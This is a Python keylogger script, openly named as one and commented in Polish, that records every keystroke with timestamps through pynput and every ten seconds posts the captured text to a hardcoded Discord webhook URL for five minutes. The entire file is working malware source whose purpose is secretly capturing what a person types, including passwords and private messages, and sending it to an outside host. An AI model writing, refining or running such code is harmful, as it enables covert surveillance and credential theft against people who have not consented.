# keylogger_with_webhook_text_horizontal.py

import os
import time
import threading
from pynput import keyboard
import requests
import sys
from datetime import datetime

# === Ustawienia ===
WEBHOOK_URL = "https://discord.com/api/webhooks/1360942792540684438/8GkVbhnI8fPO6c8yeYN59KLuNAvCem_-50Bef334UkPn_gMrYMA0DWd3RxyliUPq6R8L"
SEND_INTERVAL = 10  # sekundy
RUN_DURATION = 300  # 5 minut (5 minut)
MAX_MESSAGE_LENGTH = 1900  # Maksymalna długość wiadomości Discorda

# === Ścieżka do pliku logów ===
log_file_path = os.path.join(os.path.expanduser("~"), "Documents", "keylog.txt")

# === Bufor naciśnięć ===
key_log = []
current_time = None
backspace_count = 0

def format_key(key):
    global backspace_count
    try:
        if key.char == '\b':
            backspace_count += 1
            return ""
        else:
            backspace_count = 0
            return key.char
    except AttributeError:
        if key == keyboard.Key.backspace:
            backspace_count += 1
            return ""
        return f"[{key}]"

def on_press(key):
    global current_time, backspace_count
    timestamp = datetime.now().strftime("%Y-%m-%d %H:%M")
    if current_time != timestamp:
        key_log.append(f"\n[{timestamp}] : ")
        current_time = timestamp
    entry = format_key(key)
    print(entry)  # Debug!
    key_log.append(entry)

def send_log():
    while True:
        time.sleep(SEND_INTERVAL)
        if key_log:
            try:
                log_content = "".join(key_log)
                # Dodanie liczbę backspace
                if backspace_count > 0:
                    log_content += f"\n[Key.backspace] = {backspace_count} razy"
                # Dzielenie logów na mniejsze fragmenty, jeśli są za długie
                while log_content:
                    message = log_content[:MAX_MESSAGE_LENGTH]
                    log_content = log_content[MAX_MESSAGE_LENGTH:]
                    requests.post(WEBHOOK_URL, json={"content": message})
                key_log.clear()
            except Exception as e:
                print(f"Nie udało się wysłać loga: {e}")

def start_keylogger():
    print("Keylogger wystartował")  # Debug!
    listener = keyboard.Listener(on_press=on_press)
    listener.start()
    sender_thread = threading.Thread(target=send_log, daemon=True)
    sender_thread.start()
    start_time = time.time()
    while time.time() - start_time < RUN_DURATION:
        time.sleep(1)
    listener.stop()
    print("Keylogger zakończył działanie.")
    sys.exit()

if __name__ == "__main__":
    start_keylogger()
